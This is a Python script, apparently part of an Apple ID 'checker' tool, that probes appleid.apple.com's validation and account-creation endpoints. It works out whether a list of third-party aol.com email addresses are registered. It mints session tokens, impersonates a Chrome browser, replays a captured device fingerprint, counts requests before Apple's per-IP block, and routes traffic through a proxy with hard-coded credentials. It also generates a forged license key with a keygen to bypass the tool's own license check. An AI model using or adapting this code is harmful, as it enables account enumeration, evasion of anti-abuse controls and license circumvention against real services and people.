#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
逆向 appleid widget 会话 · 第2步: 自建会话打 validation/appleid, 看真实 body/ercd 是否随号变化。
① GET appleid.apple.com/account/manage/gs/ws/token → 取 scnt + x-apple-id-session-id + cookies(自建会话)
② POST appleid.apple.com/account/validation/appleid  body={"account":{"name":email}}
   带 widget-key + 会话令牌 + fd-client-info(复用用户抓的F); 每次用响应里滚动的新 scnt。
③ 打印 status / x-apple-i-ercd / body; 数 503 前成功枪数(per-IP配额)。
对照 6 个号(含 GT: 用引擎 create 端点判 已注册/未注册)。直连。
"""
import os
import sys
import shutil

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
try:
    sys.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

try:
    from curl_cffi import requests as rq
    BK = "curl"
except Exception:
    import requests as rq
    BK = "req"

WIDGET_KEY = "d39ba9916b7251055b22c7f910e2ea796ee65e98b2ddecea8f5dde8d9d1a815d"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36")
BOOT = "https://appleid.apple.com/account/manage/gs/ws/token"
EP = "https://appleid.apple.com/account/validation/appleid"
FD = ('{"U":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, '
      'like Gecko) Chrome/149.0.0.0 Safari/537.36","L":"en","Z":"GMT+08:00",'
      '"V":"1.1","F":"7la44j1e3NlY5BNlY5BSmHACVZXnNAApI2ApA93.1rurJhBR.uMp4UdHz13N'
      'ldjV2pNk0ug9WJ.uJtE_vEpSbuFY5BNlY5cklY5BqNAE.lTjV.ChK"}')

EMAILS = ["1227647226@aol.com", "18082951108@aol.com", "187pascal.nice@aol.com",
          "2018simona@aol.com", "zzqneveruse_x9k2@aol.com", "314644@aol.com"]


def mint(sess):
    kw = {"timeout": 20, "allow_redirects": False}
    if BK == "curl":
        kw["impersonate"] = "chrome"
    r = sess.get(BOOT, headers={"user-agent": UA, "accept": "*/*",
                                "x-apple-widget-key": WIDGET_KEY,
                                "referer": "https://appleid.apple.com/"}, **kw)
    return r.headers.get("scnt", ""), r.headers.get("x-apple-id-session-id", ""), r.status_code


def post_val(sess, sid, scnt, email, with_fd=True):
    h = {
        "user-agent": UA,
        "accept": "application/json, text/plain, */*",
        "accept-language": "en",
        "content-type": "application/json",
        "origin": "https://appleid.apple.com",
        "referer": "https://appleid.apple.com/",
        "scnt": scnt,
        "x-apple-id-session-id": sid,
        "x-apple-widget-key": WIDGET_KEY,
        "x-apple-i-request-context": "icloud",
        "x-apple-i-timezone": "Asia/Shanghai",
        "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin",
    }
    if with_fd:
        h["x-apple-i-fd-client-info"] = FD
    body = '{"account":{"name":"%s"}}' % email
    kw = {"timeout": 15, "allow_redirects": False}
    if BK == "curl":
        kw["impersonate"] = "chrome"
    r = sess.post(EP, headers=h, data=body.encode("utf-8"), **kw)
    new_scnt = r.headers.get("scnt", "") or scnt
    ercd = r.headers.get("x-apple-i-ercd", "")
    return r.status_code, ercd, (r.text or "").replace("\n", " ")[:200], new_scnt


def ground_truth(emails):
    """用引擎 create 端点判 已注册(alreadyUsed)/未注册; 失败标 ?"""
    gt = {}
    try:
        import license_guard, keygen
        mc = license_guard.machine_code()
        lic = os.path.join(HERE, 'license.key'); bak = lic + '.bak_rw'
        if os.path.exists(lic):
            shutil.copy2(lic, bak)
        with open(lic, 'w', encoding='utf-8') as f:
            f.write(keygen.make_license(mc))
        import check_appleid_create as eng
        eng._ensure_secrets(HERE)
        proxy = eng.parse_proxy('us.urp.bestgo.work:12000:USER242214-zone-custom:a52630')
        CREATE = 'https://account.apple.com/account/create/validation/appleid'
        for em in emails:
            try:
                ap = eng.AppleIDSession(proxy, max_uses=100000)
                ok, _ = eng.init_session(ap)
                if not ok:
                    gt[em] = '?'; ap.reset(); continue
                hh = {**eng.build_browser_headers(), 'Accept': 'application/json',
                      'Content-Type': 'application/json', 'Origin': 'https://account.apple.com',
                      'Referer': 'https://account.apple.com/account'}
                if ap.session_id: hh['X-Apple-ID-Session-Id'] = ap.session_id
                if ap.scnt: hh['scnt'] = ap.scnt
                if ap.hc_solution: hh['X-Apple-HC'] = ap.hc_solution
                pl = {"account": {"name": em, "person": {"name": {"firstName": "Test",
                      "lastName": "User"}, "birthday": "1990-01-15"}}}
                r = ap.session.post(CREATE, headers=hh, json=pl, proxies=ap.proxies(),
                                    timeout=15, allow_redirects=False)
                gt[em] = 'REG' if 'alreadyused' in (r.text or '').lower() else (
                    'UNREG' if r.status_code == 400 else f'{r.status_code}')
                ap.reset()
            except Exception:
                gt[em] = '?'
    except Exception as e:
        print(f"  (GT 不可用: {type(e).__name__})")
    finally:
        try:
            if os.path.exists(bak):
                shutil.copy2(bak, lic); os.remove(bak)
        except Exception:
            pass
    return gt


def main():
    print(f"后端 {BK} | 自建 appleid widget 会话打 validation/appleid")
    print("=" * 94)
    print("取 ground-truth (引擎 create 端点) ...")
    gt = ground_truth(EMAILS)
    print(f"GT: {gt}")

    s = rq.Session()
    scnt, sid, bootcode = mint(s)
    print(f"\nmint gs/ws/token -> {bootcode} | sid={sid[:20]}... scnt={'有' if scnt else '无'}")
    if not (scnt and sid):
        print("未取到会话令牌, 停止。")
        return

    print("\n[A] 带 fd-client-info, 逐号打 (滚动 scnt):")
    ok_streak = 0
    blocked = False
    for em in EMAILS:
        code, ercd, body, scnt = post_val(s, sid, scnt, em, with_fd=True)
        print(f"  ■ {em:28} GT={gt.get(em,'?'):5} [{code}] ercd={ercd!r} body={body}")
        if code == 200 and not blocked:
            ok_streak += 1
        if code == 503:
            blocked = True
    print(f"    → 503前成功 {ok_streak} 枪")

    # 无 fd 对照(单枪, 新会话)
    s2 = rq.Session()
    scnt2, sid2, _ = mint(s2)
    if scnt2 and sid2:
        code, ercd, body, _ = post_val(s2, sid2, scnt2, EMAILS[0], with_fd=False)
        print(f"\n[B] 无 fd-client-info 单枪: [{code}] ercd={ercd!r} body={body}")


if __name__ == "__main__":
    main()
